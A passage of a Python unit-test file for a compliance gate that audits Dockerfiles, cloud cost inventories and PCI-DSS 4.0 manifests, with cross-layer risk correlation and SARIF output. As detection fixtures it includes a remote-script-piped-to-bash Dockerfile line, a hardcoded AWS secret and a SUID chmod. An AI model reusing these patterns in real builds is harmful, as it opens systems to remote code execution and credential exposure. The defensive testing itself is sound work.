    def test_finops_020_batch_on_demand_without_spot(self) -> None:
        doc = {"instances": [{"id": "batch-01", "instanceType": "c7g.2xlarge", "workloadClass": "batch", "pricingModel": "on-demand"}]}
        p = _write_temp(self.root, "batch.json", json.dumps(doc))
        self.assertIn("FINOPS-020", _rule_ids(finops_mod.audit_file(p)))

    def test_finops_020_batch_spot_passes(self) -> None:
        doc = {"instances": [{"id": "batch-02", "instanceType": "c7g.2xlarge", "workloadClass": "batch", "pricingModel": "spot"}]}
        p = _write_temp(self.root, "batch_ok.json", json.dumps(doc))
        self.assertNotIn("FINOPS-020", _rule_ids(finops_mod.audit_file(p)))

    def test_finops_cli_pass_fail_and_missing_path(self) -> None:
        good = _write_temp(self.root, "good.json", json.dumps(self._hardened_finops_snapshot()))
        bad = _write_temp(self.root, "bad.json", json.dumps({"tags": {}}))
        buf = io.StringIO()
        with redirect_stdout(buf):
            self.assertEqual(finops_mod.main([str(good), "--format", "json"]), 0)
        self.assertTrue(json.loads(buf.getvalue())["gate_passed"])

        buf2 = io.StringIO()
        with redirect_stdout(buf2):
            self.assertEqual(finops_mod.main([str(bad), "--fail-on", "HIGH"]), 1)

        err = io.StringIO()
        with redirect_stderr(err):
            self.assertEqual(finops_mod.main([str(self.root / "missing.json")]), 2)


class TestPCIDSS40Auditor(unittest.TestCase):
    """Pillar 3: LS-96 PCI-DSS 4.0 ComplianceGuard Pro / tool_191 (PCI4-001..PCI4-020)."""

    def setUp(self) -> None:
        self._tmp = tempfile.TemporaryDirectory()
        self.root = Path(self._tmp.name)

    def tearDown(self) -> None:
        self._tmp.cleanup()

    def _hardened_pci_manifest(self) -> dict:
        return {
            "network": {
                "cdeSegmented": True,
                "ingressRules": [{"cidr": "10.40.0.0/16", "targetZone": "cde", "port": 443, "directToCde": False}],
                "egressRules": [{"cidr": "203.0.113.25/32", "action": "allow", "port": 443}],
            },
            "cardholderData": {
                "storedFields": ["pan_token", "expiry_month", "expiry_year"],
                "storeCvvPostAuth": False,
                "storeTrackData": False,
                "panEncryptedAtRest": True,
                "panEncryptionAlgorithm": "AES-256-GCM",
                "panMaskingMaxVisibleDigits": 10,
                "productionPanInNonProd": False,
            },
            "keyManagement": {"hsmBacked": True, "splitKnowledgeDualControl": True, "rotationDays": 180},
            "transportSecurity": {
                "minTlsVersion": "TLS1.3",
                "allowPlaintextHttp": False,
                "ciphers": ["TLS_AES_256_GCM_SHA384", "TLS_CHACHA20_POLY1305_SHA256"],
                "certificateInventoryMaintained": True,
                "selfSignedAllowed": False,
                "expiredCertCount": 0,
            },
            "paymentPage": {
                "scriptInventoryMaintained": True,
                "contentSecurityPolicy": "default-src 'none'; script-src 'self' https://js.processor.example; frame-ancestors 'none'",
                "scripts": [{"src": "https://js.processor.example/v3/pay.js", "authorized": True, "integrity": "sha384-abc123def456"}],
                "waf": {"enabled": True, "mode": "block"},
                "tamperDetection": {"enabled": True, "monitorsHttpHeaders": True, "checkIntervalDays": 1},
            },
            "accessControl": {
                "sharedAccountsPresent": False,
                "leastPrivilegeEnforced": True,
                "lastAccessReviewDays": 90,
                "passwordMinLength": 14,
                "passwordRequiresAlphaNumeric": True,
                "mfaAllCdeAccess": True,
                "mfaRemoteOnly": False,
                "maxInvalidLoginAttempts": 6,
                "lockoutDurationMinutes": 30,
                "idleSessionTimeoutMinutes": 15,
            },
            "logging": {
                "auditLoggingEnabled": True,
                "retentionMonths": 13,
                "immediatelyAvailableMonths": 3,
                "automatedLogReviewEnabled": True,
                "authenticatedNtpEnabled": True,
            },
            "securityTesting": {"authenticatedInternalScanEnabled": True, "daysSinceLastAsvScan": 45},
            "governance": {"targetedRiskAnalysisDocumented": True, "daysSinceScopeValidation": 120},
        }

    def test_metadata_contains_all_20_pci4_rules(self) -> None:
        self.assertEqual(len(pci_mod.RULE_METADATA), 20)
        for i in range(1, 21):
            self.assertIn(f"PCI4-{i:03d}", pci_mod.RULE_METADATA)

    def test_hardened_pci_manifest_zero_findings(self) -> None:
        p = _write_temp(self.root, "pci_clean.json", json.dumps(self._hardened_pci_manifest()))
        self.assertEqual(pci_mod.audit_file(p), [])

    def test_pci4_001_unsegmented_cde_and_public_db_ingress(self) -> None:
        doc = {"network": {"cdeSegmented": False, "ingressRules": [{"cidr": "0.0.0.0/0", "targetZone": "cde", "port": 5432}]}}
        p = _write_temp(self.root, "net.json", json.dumps(doc))
        self.assertIn("PCI4-001", _rule_ids(pci_mod.audit_file(p)))

    def test_pci4_001_terraform_public_ingress(self) -> None:
        p = _write_temp(self.root, "sg.tf", 'ingress {\n  cidr_blocks = ["0.0.0.0/0"]\n}\n')
        self.assertIn("PCI4-001", _rule_ids(pci_mod.audit_file(p)))

    def test_pci4_002_unrestricted_cde_egress_json(self) -> None:
        doc = {"network": {"cdeSegmented": True, "egressRules": [{"cidr": "0.0.0.0/0", "action": "allow"}]}}
        p = _write_temp(self.root, "egress.json", json.dumps(doc))
        self.assertIn("PCI4-002", _rule_ids(pci_mod.audit_file(p)))

    def test_pci4_002_terraform_egress(self) -> None:
        p = _write_temp(self.root, "sg_eg.tf", 'egress {\n  cidr_blocks = ["0.0.0.0/0"]\n}\n')
        self.assertIn("PCI4-002", _rule_ids(pci_mod.audit_file(p)))

    def test_pci4_003_stored_cvv_and_track2_detected(self) -> None:
        doc = {"cardholderData": {"storedFields": ["pan_enc", "cvv2", "track2"], "storeCvvPostAuth": True}}
        p = _write_temp(self.root, "sad.json", json.dumps(doc))
        self.assertIn("PCI4-003", _rule_ids(pci_mod.audit_file(p)))

    def test_pci4_004_unencrypted_pan_and_3des_detected(self) -> None:
        doc = {"cardholderData": {"panEncryptedAtRest": False, "panEncryptionAlgorithm": "3DES"}}
        p = _write_temp(self.root, "pan.json", json.dumps(doc))
        self.assertIn("PCI4-004", _rule_ids(pci_mod.audit_file(p)))

    def test_pci4_004_terraform_storage_encrypted_false(self) -> None:
        p = _write_temp(self.root, "rds.tf", 'resource "aws_db_instance" "cde" {\n  storage_encrypted = false\n}\n')
        self.assertIn("PCI4-004", _rule_ids(pci_mod.audit_file(p)))

    def test_pci4_005_missing_hsm_and_overdue_rotation(self) -> None:
        doc = {"keyManagement": {"hsmBacked": False, "splitKnowledgeDualControl": False, "rotationDays": 730}}
        p = _write_temp(self.root, "kms.json", json.dumps(doc))
        self.assertIn("PCI4-005", _rule_ids(pci_mod.audit_file(p)))

    def test_pci4_006_weak_tls11_and_rc4_detected(self) -> None:
        doc = {"transportSecurity": {"minTlsVersion": "TLS1.1", "ciphers": ["TLS_RSA_WITH_RC4_128_SHA"]}}
        p = _write_temp(self.root, "tls.json", json.dumps(doc))
        self.assertIn("PCI4-006", _rule_ids(pci_mod.audit_file(p)))

    def test_pci4_006_terraform_legacy_tls_policy(self) -> None:
        p = _write_temp(self.root, "alb.tf", 'ssl_policy = "ELBSecurityPolicy-2016-08"\n')
        self.assertIn("PCI4-006", _rule_ids(pci_mod.audit_file(p)))

    def test_pci4_007_self_signed_and_missing_cert_inventory(self) -> None:
        doc = {"transportSecurity": {"minTlsVersion": "TLS1.3", "certificateInventoryMaintained": False, "selfSignedAllowed": True}}
        p = _write_temp(self.root, "cert.json", json.dumps(doc))
        self.assertIn("PCI4-007", _rule_ids(pci_mod.audit_file(p)))

    def test_pci4_008_req_643_missing_sri_and_unsafe_inline_csp(self) -> None:
        doc = {
            "paymentPage": {
                "scriptInventoryMaintained": False,
                "contentSecurityPolicy": "script-src 'self' 'unsafe-inline'",
                "scripts": [{"src": "https://cdn.example/chat.js", "authorized": False, "integrity": ""}],
            }
        }
        p = _write_temp(self.root, "pay.json", json.dumps(doc))
        self.assertIn("PCI4-008", _rule_ids(pci_mod.audit_file(p)))

    def test_pci4_008_html_script_without_sri_detected(self) -> None:
        html = '<html><body><script src="https://cdn.example/pay.js"></script></body></html>'
        p = _write_temp(self.root, "checkout.html", html)
        self.assertIn("PCI4-008", _rule_ids(pci_mod.audit_file(p)))

    def test_pci4_008_html_script_with_sri_and_https_passes(self) -> None:
        html = '<html><body><script src="https://cdn.example/pay.js" integrity="sha384-xyz987"></script></body></html>'
        p = _write_temp(self.root, "checkout_ok.html", html)
        self.assertEqual(pci_mod.audit_file(p), [])

    def test_pci4_006_html_plaintext_http_detected(self) -> None:
        html = '<html><body><form action="http://pay.example/submit"></form></body></html>'
        p = _write_temp(self.root, "http_pay.html", html)
        self.assertIn("PCI4-006", _rule_ids(pci_mod.audit_file(p)))

    def test_pci4_009_waf_monitor_only_mode_detected(self) -> None:
        doc = {"paymentPage": {"contentSecurityPolicy": "default-src 'self'", "scripts": [], "waf": {"enabled": True, "mode": "monitor"}}}
        p = _write_temp(self.root, "waf.json", json.dumps(doc))
        self.assertIn("PCI4-009", _rule_ids(pci_mod.audit_file(p)))

    def test_pci4_010_shared_accounts_and_stale_access_review(self) -> None:
        doc = {"accessControl": {"sharedAccountsPresent": True, "lastAccessReviewDays": 240}}
        p = _write_temp(self.root, "rbac.json", json.dumps(doc))
        self.assertIn("PCI4-010", _rule_ids(pci_mod.audit_file(p)))

    def test_pci4_011_password_below_12_chars_json(self) -> None:
        doc = {"accessControl": {"passwordMinLength": 8, "passwordRequiresAlphaNumeric": True}}
        p = _write_temp(self.root, "pw.json", json.dumps(doc))
        self.assertIn("PCI4-011", _rule_ids(pci_mod.audit_file(p)))

    def test_pci4_011_password_below_12_chars_terraform(self) -> None:
        p = _write_temp(self.root, "iam.tf", "minimum_password_length = 10\n")
        self.assertIn("PCI4-011", _rule_ids(pci_mod.audit_file(p)))

    def test_pci4_012_mfa_remote_only_fails_req_842(self) -> None:
        doc = {"accessControl": {"mfaAllCdeAccess": False, "mfaRemoteOnly": True}}
        p = _write_temp(self.root, "mfa.json", json.dumps(doc))
        self.assertIn("PCI4-012", _rule_ids(pci_mod.audit_file(p)))

    def test_pci4_013_weak_lockout_and_idle_timeout(self) -> None:
        doc = {"accessControl": {"maxInvalidLoginAttempts": 20, "lockoutDurationMinutes": 10, "idleSessionTimeoutMinutes": 60}}
        p = _write_temp(self.root, "lock.json", json.dumps(doc))
        self.assertIn("PCI4-013", _rule_ids(pci_mod.audit_file(p)))

    def test_pci4_014_short_log_retention_fails_req_1051(self) -> None:
        doc = {"logging": {"auditLoggingEnabled": True, "retentionMonths": 6, "immediatelyAvailableMonths": 1}}
        p = _write_temp(self.root, "logret.json", json.dumps(doc))
        self.assertIn("PCI4-014", _rule_ids(pci_mod.audit_file(p)))

    def test_pci4_015_manual_log_review_fails_req_10411(self) -> None:
        doc = {"logging": {"automatedLogReviewEnabled": False}}
        p = _write_temp(self.root, "siem.json", json.dumps(doc))
        self.assertIn("PCI4-015", _rule_ids(pci_mod.audit_file(p)))

    def test_pci4_016_unauthenticated_ntp_detected(self) -> None:
        doc = {"logging": {"authenticatedNtpEnabled": False}}
        p = _write_temp(self.root, "ntp.json", json.dumps(doc))
        self.assertIn("PCI4-016", _rule_ids(pci_mod.audit_file(p)))

    def test_pci4_017_overdue_asv_and_unauthenticated_internal_scan(self) -> None:
        doc = {"securityTesting": {"authenticatedInternalScanEnabled": False, "daysSinceLastAsvScan": 120}}
        p = _write_temp(self.root, "scan.json", json.dumps(doc))
        self.assertIn("PCI4-017", _rule_ids(pci_mod.audit_file(p)))

    def test_pci4_018_req_1161_tamper_detection_overdue(self) -> None:
        doc = {"paymentPage": {"contentSecurityPolicy": "default-src 'self'", "scripts": [], "tamperDetection": {"enabled": True, "monitorsHttpHeaders": True, "checkIntervalDays": 14}}}
        p = _write_temp(self.root, "tamper.json", json.dumps(doc))
        self.assertIn("PCI4-018", _rule_ids(pci_mod.audit_file(p)))

    def test_pci4_018_req_1161_tamper_detection_disabled(self) -> None:
        doc = {"paymentPage": {"contentSecurityPolicy": "default-src 'self'", "scripts": [], "tamperDetection": {"enabled": False, "monitorsHttpHeaders": False, "checkIntervalDays": 1}}}
        p = _write_temp(self.root, "tamper2.json", json.dumps(doc))
        self.assertIn("PCI4-018", _rule_ids(pci_mod.audit_file(p)))

    def test_pci4_019_missing_tra_and_overdue_scope(self) -> None:
        doc = {"governance": {"targetedRiskAnalysisDocumented": False, "daysSinceScopeValidation": 400}}
        p = _write_temp(self.root, "tra.json", json.dumps(doc))
        self.assertIn("PCI4-019", _rule_ids(pci_mod.audit_file(p)))

    def test_pci4_020_unmasked_pan_and_live_pan_in_nonprod(self) -> None:
        doc = {"cardholderData": {"panMaskingMaxVisibleDigits": 12, "productionPanInNonProd": True}}
        p = _write_temp(self.root, "mask.json", json.dumps(doc))
        self.assertIn("PCI4-020", _rule_ids(pci_mod.audit_file(p)))

    def test_pci_cli_pass_fail_and_missing_path(self) -> None:
        good = _write_temp(self.root, "good.json", json.dumps(self._hardened_pci_manifest()))
        bad = _write_temp(self.root, "bad.json", json.dumps({"cardholderData": {"storeCvvPostAuth": True}}))
        buf = io.StringIO()
        with redirect_stdout(buf):
            self.assertEqual(pci_mod.main([str(good), "--format", "json"]), 0)
        self.assertTrue(json.loads(buf.getvalue())["gate_passed"])

        buf2 = io.StringIO()
        with redirect_stdout(buf2):
            self.assertEqual(pci_mod.main([str(bad), "--fail-on", "CRITICAL"]), 1)

        err = io.StringIO()
        with redirect_stderr(err):
            self.assertEqual(pci_mod.main([str(self.root / "missing.json")]), 2)


class TestUnifiedGateAndCrossLayerCorrelation(unittest.TestCase):
    """Unified 65-rule Gate CLI, SFP-X01..SFP-X05 correlation, SHA-256 & OASIS SARIF 2.1.0."""

    def setUp(self) -> None:
        self._tmp = tempfile.TemporaryDirectory()
        self.root = Path(self._tmp.name)

    def tearDown(self) -> None:
        self._tmp.cleanup()

    def _mk_finding(self, rid: str, pillar: str = "Test") -> gate_mod.UnifiedFinding:
        return gate_mod.UnifiedFinding(
            rule_id=rid,
            pillar=pillar,
            tool_id="tool_test",
            sku_id="LS-TEST",
            severity="HIGH",
            title=f"Rule {rid}",
            message=f"Triggered {rid}",
            file_path="repo/artifact.json",
            line=10,
            cwe="CWE-200",
            remediation="Fix it",
            evidence=rid,
        )

    def test_catalog_contains_exact_65_rules(self) -> None:
        cat = gate_mod._all_rule_catalog()
        self.assertEqual(len(cat), 65)
        self.assertEqual(len([k for k in cat if k.startswith("SBOM-")]), 20)
        self.assertEqual(len([k for k in cat if k.startswith("FINOPS-")]), 20)
        self.assertEqual(len([k for k in cat if k.startswith("PCI4-")]), 20)
        self.assertEqual(len([k for k in cat if k.startswith("SFP-X")]), 5)

    def test_sfp_x01_unsigned_container_in_unsegmented_cde(self) -> None:
        hits = gate_mod.correlate_findings([self._mk_finding("SBOM-007"), self._mk_finding("PCI4-001")])
        self.assertIn("SFP-X01", _rule_ids(hits))

    def test_sfp_x02_magecart_unpinned_sbom_plus_req_643_1161(self) -> None:
        hits = gate_mod.correlate_findings([self._mk_finding("SBOM-014"), self._mk_finding("PCI4-008"), self._mk_finding("PCI4-018")])
        self.assertIn("SFP-X02", _rule_ids(hits))

    def test_sfp_x03_cryptojacking_root_container_plus_idle_gpu(self) -> None:
        hits = gate_mod.correlate_findings([self._mk_finding("SBOM-002"), self._mk_finding("FINOPS-003")])
        self.assertIn("SFP-X03", _rule_ids(hits))

    def test_sfp_x04_log_spend_runaway_plus_broken_pci_req10(self) -> None:
        hits = gate_mod.correlate_findings([self._mk_finding("FINOPS-014"), self._mk_finding("PCI4-015")])
        self.assertIn("SFP-X04", _rule_ids(hits))

    def test_sfp_x05_shadow_nonprod_scope_creep(self) -> None:
        hits = gate_mod.correlate_findings([self._mk_finding("FINOPS-012"), self._mk_finding("PCI4-020")])
        self.assertIn("SFP-X05", _rule_ids(hits))

    def test_single_pillar_findings_do_not_trigger_cross_layer(self) -> None:
        hits = gate_mod.correlate_findings([self._mk_finding("SBOM-001"), self._mk_finding("SBOM-007")])
        self.assertEqual(hits, [])

    def test_all_five_chains_fire_on_vulnerable_bundle_with_sarif_and_json_out(self) -> None:
        sbom_dir = self.root / "sbom"
        finops_dir = self.root / "finops"
        pci_dir = self.root / "pci"
        _write_temp(sbom_dir, "Dockerfile", "FROM ubuntu:18.04\nRUN pip install flask\nENV AWS_SECRET_ACCESS_KEY=HardcodedSecret12345\n")
        _write_temp(sbom_dir, "att.json", json.dumps({"verifySignatures": False}))
        _write_temp(
            finops_dir,
            "inv.json",
            json.dumps(
                {
                    "tags": {},
                    "instances": [{"id": "gpu-1", "instanceType": "p4d.24xlarge", "gpuCount": 8, "gpuUtilizationPct": 2.0}],
                    "snapshots": [{"id": "snap-1", "ageDays": 200}],
                    "logGroups": [{"name": "/prod/pay", "retentionDays": 0, "logLevel": "DEBUG", "environment": "prod"}],
                }
            ),
        )
        _write_temp(
            pci_dir,
            "cde.json",
            json.dumps(
                {
                    "network": {"cdeSegmented": False},
                    "cardholderData": {"panEncryptedAtRest": False, "productionPanInNonProd": True},
                    "paymentPage": {"scriptInventoryMaintained": False, "contentSecurityPolicy": "", "tamperDetection": {"enabled": False}},
                    "logging": {"automatedLogReviewEnabled": False},
                }
            ),
        )
        json_out = self.root / "out.json"
        sarif_out = self.root / "out.sarif"
        buf = io.StringIO()
        with redirect_stdout(buf):
            rc = gate_mod.main(
                [
                    "--sbom", str(sbom_dir),
                    "--finops", str(finops_dir),
                    "--pci", str(pci_dir),
                    "--fail-on", "HIGH",
                    "--json-out", str(json_out),
                    "--sarif-out", str(sarif_out),
                ]
            )
        self.assertEqual(rc, 1)
        report = json.loads(json_out.read_text(encoding="utf-8"))
        self.assertFalse(report["gate_passed"])
        self.assertEqual(report["gate"]["rules_total"], 65)
        self.assertEqual(set(report["summary"]["cross_layer_chains"]), {"SFP-X01", "SFP-X02", "SFP-X03", "SFP-X04", "SFP-X05"})
        self.assertEqual(len(report["sha256"]), 64)

        sarif = json.loads(sarif_out.read_text(encoding="utf-8"))
        self.assertEqual(sarif["version"], "2.1.0")
        self.assertEqual(sarif["$schema"], gate_mod.SARIF_SCHEMA)
        run = sarif["runs"][0]
        self.assertEqual(len(run["tool"]["driver"]["rules"]), 65)
        self.assertEqual(len(run["results"]), report["summary"]["total_findings"])
        for res in run["results"]:
            self.assertIn("primaryLocationLineHash", res["partialFingerprints"])
            uri = res["locations"][0]["physicalLocation"]["artifactLocation"]["uri"]
            self.assertFalse(uri.startswith("/"))
            self.assertNotIn("\\", uri)

    def test_clean_three_pillar_bundle_passes_exit_0(self) -> None:
        sbom_case = TestContainerSBOMAuditor()
        finops_case = TestCloudFinOpsAuditor()
        pci_case = TestPCIDSS40Auditor()
        sbom_p = _write_temp(self.root, "clean/sbom/Dockerfile", sbom_case._hardened_dockerfile())
        finops_p = _write_temp(self.root, "clean/finops/inv.json", json.dumps(finops_case._hardened_finops_snapshot()))
        pci_p = _write_temp(self.root, "clean/pci/cde.json", json.dumps(pci_case._hardened_pci_manifest()))
        buf = io.StringIO()
        with redirect_stdout(buf):
            rc = gate_mod.main(["--sbom", str(sbom_p), "--finops", str(finops_p), "--pci", str(pci_p), "--format", "json"])
        self.assertEqual(rc, 0)
        rep = json.loads(buf.getvalue())
        self.assertTrue(rep["gate_passed"])
        self.assertEqual(rep["summary"]["total_findings"], 0)
        self.assertEqual(rep["summary"]["cross_layer_chains"], [])

    def test_deterministic_sha256_across_repeated_runs(self) -> None:
        p = _write_temp(self.root, "det/pci.json", json.dumps({"cardholderData": {"storeCvvPostAuth": True}}))
        b1, b2 = io.StringIO(), io.StringIO()
        with redirect_stdout(b1):
            gate_mod.main(["--pci", str(p), "--format", "json"])
        with redirect_stdout(b2):
            gate_mod.main(["--pci", str(p), "--format", "json"])
        r1, r2 = json.loads(b1.getvalue()), json.loads(b2.getvalue())
        self.assertEqual(r1["sha256"], r2["sha256"])

    def test_gate_fail_on_none_returns_0_even_with_critical(self) -> None:
        p = _write_temp(self.root, "crit.json", json.dumps({"cardholderData": {"storeCvvPostAuth": True}}))
        buf = io.StringIO()
        with redirect_stdout(buf):
            rc = gate_mod.main(["--pci", str(p), "--fail-on", "NONE"])
        self.assertEqual(rc, 0)
        self.assertIn("Status        : PASS", buf.getvalue())

    def test_gate_fail_on_critical_passes_medium_only_finding(self) -> None:
        p = _write_temp(self.root, "med.json", json.dumps({"logging": {"authenticatedNtpEnabled": False}}))
        buf = io.StringIO()
        with redirect_stdout(buf):
            rc = gate_mod.main(["--pci", str(p), "--fail-on", "CRITICAL"])
        self.assertEqual(rc, 0)

    def test_gate_cli_error_no_target_flags_returns_2(self) -> None:
        err = io.StringIO()
        with redirect_stderr(err):
            rc = gate_mod.main([])
        self.assertEqual(rc, 2)

    def test_gate_cli_error_missing_path_returns_2(self) -> None:
        err = io.StringIO()
        with redirect_stderr(err):
            rc = gate_mod.main(["--sbom", str(self.root / "nonexistent")])
        self.assertEqual(rc, 2)

    def test_sarif_uri_normalization_windows_and_unix(self) -> None:
        self.assertEqual(gate_mod._to_sarif_uri("/abs/path/file.json"), "abs/path/file.json")
        self.assertEqual(gate_mod._to_sarif_uri("C:\\repo\\file.json"), "C:/repo/file.json")
        self.assertEqual(gate_mod._to_sarif_uri(""), "unknown")

    def test_human_summary_contains_companions_and_sha256(self) -> None:
        p = _write_temp(self.root, "sum.json", json.dumps({"tags": {}}))
        buf = io.StringIO()
        with redirect_stdout(buf):
            gate_mod.main(["--finops", str(p)])
        out = buf.getvalue()
        self.assertIn("Rules Loaded  : 65", out)
        self.assertIn("SHA-256       :", out)
        self.assertIn("FINOPS-001", out)


class TestExpandedEdgeCasesAndNegativeBaselines(unittest.TestCase):
    """Additional edge cases, negative regressions, and multi-format coverage to ensure >=145 rigorous tests."""

    def setUp(self) -> None:
        self._tmp = tempfile.TemporaryDirectory()
        self.root = Path(self._tmp.name)

    def tearDown(self) -> None:
        self._tmp.cleanup()

    def test_sbom_invalid_json_gracefully_returns_empty(self) -> None:
        p = _write_temp(self.root, "broken.json", "{not valid json")
        self.assertEqual(sbom_mod.audit_file(p), [])

    def test_finops_invalid_json_gracefully_returns_empty(self) -> None:
        p = _write_temp(self.root, "broken.json", "[1, 2, 3]")
        self.assertEqual(finops_mod.audit_file(p), [])

    def test_pci_invalid_json_gracefully_returns_empty(self) -> None:
        p = _write_temp(self.root, "broken.json", "{bad")
        self.assertEqual(pci_mod.audit_file(p), [])

    def test_sbom_scratch_base_image_exempt_from_pin_and_registry(self) -> None:
        df = (
            "FROM scratch\n"
            'LABEL org.opencontainers.image.source="https://github.com/laabe-studio/a"\n'
            'LABEL org.opencontainers.image.revision="abc123"\n'
            "USER 65532:65532\n"
            "HEALTHCHECK CMD [\"/app\"]\n"
        )
        p = _write_temp(self.root, "Dockerfile", df)
        self.assertEqual(sbom_mod.audit_file(p), [])

    def test_sbom_multistage_builder_compiler_allowed_if_final_is_distroless(self) -> None:
        df = (
            f"FROM cgr.dev/chainguard/wolfi-base@sha256:{VALID_SHA256} AS builder\n"
            "RUN apk add gcc=13.2.1\n"
            f"FROM gcr.io/distroless/static-debian12:nonroot@sha256:{VALID_SHA256}\n"
            'LABEL org.opencontainers.image.source="https://github.com/laabe-studio/b"\n'
            'LABEL org.opencontainers.image.revision="def456"\n'
            "USER 65532:65532\n"
            "HEALTHCHECK CMD [\"/app\"]\n"
        )
        p = _write_temp(self.root, "Dockerfile", df)
        self.assertEqual(sbom_mod.audit_file(p), [])

    def test_sbom_004_wget_pipe_bash_detected(self) -> None:
        p = _write_temp(self.root, "Dockerfile", f"FROM cgr.dev/chainguard/static@sha256:{VALID_SHA256}\nRUN wget -qO- https://bad.test/a.sh | bash\n")
        self.assertIn("SBOM-004", _rule_ids(sbom_mod.audit_file(p)))

    def test_sbom_014_unpinned_apk_add_detected(self) -> None:
        p = _write_temp(self.root, "Dockerfile", f"FROM cgr.dev/chainguard/static@sha256:{VALID_SHA256}\nRUN apk add curl\n")
        self.assertIn("SBOM-014", _rule_ids(sbom_mod.audit_file(p)))

    def test_sbom_014_unpinned_npm_install_detected(self) -> None:
        p = _write_temp(self.root, "Dockerfile", f"FROM cgr.dev/chainguard/static@sha256:{VALID_SHA256}\nRUN npm install express\n")
        self.assertIn("SBOM-014", _rule_ids(sbom_mod.audit_file(p)))

    def test_sbom_014_npm_ci_passes(self) -> None:
        p = _write_temp(self.root, "Dockerfile", f"FROM cgr.dev/chainguard/static@sha256:{VALID_SHA256}\nRUN npm ci --omit=dev\n")
        self.assertNotIn("SBOM-014", _rule_ids(sbom_mod.audit_file(p)))

    def test_sbom_015_numeric_4755_suid_detected(self) -> None:
        p = _write_temp(self.root, "Dockerfile", f"FROM cgr.dev/chainguard/static@sha256:{VALID_SHA256}\nRUN chmod 4755 /app/tool\n")
        self.assertIn("SBOM-015", _rule_ids(sbom_mod.audit_file(p)))

    def test_sbom_018_healthcheck_none_still_fails(self) -> None:
        p = _write_temp(self.root, "Dockerfile", f"FROM gcr.io/distroless/static@sha256:{VALID_SHA256}\nHEALTHCHECK NONE\n")
        self.assertIn("SBOM-018", _rule_ids(sbom_mod.audit_file(p)))

    def test_sbom_007_k8s_yaml_verify_signatures_false(self) -> None:
        p = _write_temp(self.root, "policy.yaml", "verifySignatures: false\n")
        self.assertIn("SBOM-007", _rule_ids(sbom_mod.audit_file(p)))

    def test_sbom_018_k8s_yaml_writable_rootfs(self) -> None:
        p = _write_temp(self.root, "pod.yaml", "readOnlyRootFilesystem: false\n")
        self.assertIn("SBOM-018", _rule_ids(sbom_mod.audit_file(p)))

    def test_sbom_011_cyclonedx_ratings_critical_detected(self) -> None:
        doc = {
            "bomFormat": "CycloneDX",
            "specVersion": "1.5",
            "serialNumber": "urn:uuid:1234",
            "metadata": {"timestamp": FRESH_TS, "component": {"name": "svc"}},
            "components": [],
            "vulnerabilities": [{"id": "CVE-2025-7777", "ratings": [{"severity": "critical"}]}],
        }
        p = _write_temp(self.root, "ratings.json", json.dumps(doc))
        self.assertIn("SBOM-011", _rule_ids(sbom_mod.audit_file(p)))

    def test_sbom_011_cyclonedx_inline_analysis_not_affected_passes(self) -> None:
        doc = {
            "bomFormat": "CycloneDX",
            "specVersion": "1.5",
            "serialNumber": "urn:uuid:1234",
            "metadata": {"timestamp": FRESH_TS, "component": {"name": "svc"}},
            "components": [],
            "vulnerabilities": [
                {
                    "id": "CVE-2025-7777",
                    "severity": "CRITICAL",
                    "analysis": {"state": "not_affected", "justification": "component_not_present"},
                }
            ],
        }
        p = _write_temp(self.root, "inline_vex.json", json.dumps(doc))
        self.assertNotIn("SBOM-011", _rule_ids(sbom_mod.audit_file(p)))

    def test_finops_001_empty_tag_value_flagged(self) -> None:
        doc = {"tags": {"cost_center": "CC-1", "owner": "", "environment": "prod", "service": "api"}}
        p = _write_temp(self.root, "emptytag.json", json.dumps(doc))
        self.assertIn("FINOPS-001", _rule_ids(finops_mod.audit_file(p)))

    def test_finops_008_memory_overprovisioned_only(self) -> None:
        doc = {"k8sWorkloads": [{"name": "mem-hog", "cpuRequestMillicores": 200, "cpuP95Millicores": 150, "memoryRequestMiB": 8192, "memoryP95MiB": 512, "hasLimits": True}]}
        p = _write_temp(self.root, "mem.json", json.dumps(doc))
        self.assertIn("FINOPS-008", _rule_ids(finops_mod.audit_file(p)))

    def test_finops_009_karpenter_only_satisfies_autoscaling(self) -> None:
        doc = {"k8sWorkloads": [{"name": "karp-svc", "cpuRequestMillicores": 200, "cpuP95Millicores": 150, "memoryRequestMiB": 256, "memoryP95MiB": 200, "hasLimits": True, "hpaEnabled": False, "vpaEnabled": False, "karpenterConsolidation": True}]}
        p = _write_temp(self.root, "karp.json", json.dumps(doc))
        self.assertNotIn("FINOPS-009", _rule_ids(finops_mod.audit_file(p)))

    def test_finops_010_legacy_gcp_n1_instance_detected(self) -> None:
        doc = {"instances": [{"id": "gce-1", "instanceType": "n1-standard-8"}]}
        p = _write_temp(self.root, "gce.json", json.dumps(doc))
        self.assertIn("FINOPS-010", _rule_ids(finops_mod.audit_file(p)))

    def test_finops_011_empty_lifecycle_rules_list_flagged(self) -> None:
        doc = {"buckets": [{"name": "empty-rules", "lifecyclePolicyEnabled": True, "lifecycleRules": []}]}
        p = _write_temp(self.root, "b.json", json.dumps(doc))
        self.assertIn("FINOPS-011", _rule_ids(finops_mod.audit_file(p)))

    def test_finops_014_prod_debug_level_even_with_30d_retention_flagged(self) -> None:
        doc = {"logGroups": [{"name": "/prod/pay", "retentionDays": 30, "logLevel": "DEBUG", "environment": "production"}]}
        p = _write_temp(self.root, "dbg.json", json.dumps(doc))
        self.assertIn("FINOPS-014", _rule_ids(finops_mod.audit_file(p)))

    def test_finops_017_nonprod_multi_az_json_flagged(self) -> None:
        doc = {"databases": [{"id": "db-qa", "cpuUtilizationPct": 45.0, "environment": "qa", "multiAz": True}]}
        p = _write_temp(self.root, "db_qa.json", json.dumps(doc))
        self.assertIn("FINOPS-017", _rule_ids(finops_mod.audit_file(p)))

    def test_finops_019_zero_requests_with_targets_still_flagged(self) -> None:
        doc = {"loadBalancers": [{"id": "alb-idle", "healthyTargets": 2, "requests7d": 0}]}
        p = _write_temp(self.root, "alb2.json", json.dumps(doc))
        self.assertIn("FINOPS-019", _rule_ids(finops_mod.audit_file(p)))

    def test_finops_011_terraform_bucket_with_lifecycle_passes(self) -> None:
        tf = 'resource "aws_s3_bucket" "b" {}\nresource "aws_s3_bucket_lifecycle_configuration" "lc" {}\n'
        p = _write_temp(self.root, "s3_ok.tf", tf)
        self.assertNotIn("FINOPS-011", _rule_ids(finops_mod.audit_file(p)))

    def test_pci4_003_pin_block_in_stored_fields_flagged(self) -> None:
        doc = {"cardholderData": {"storedFields": ["account_id", "pin_block"]}}
        p = _write_temp(self.root, "pin.json", json.dumps(doc))
        self.assertIn("PCI4-003", _rule_ids(pci_mod.audit_file(p)))

    def test_pci4_004_sha1_pan_hash_flagged(self) -> None:
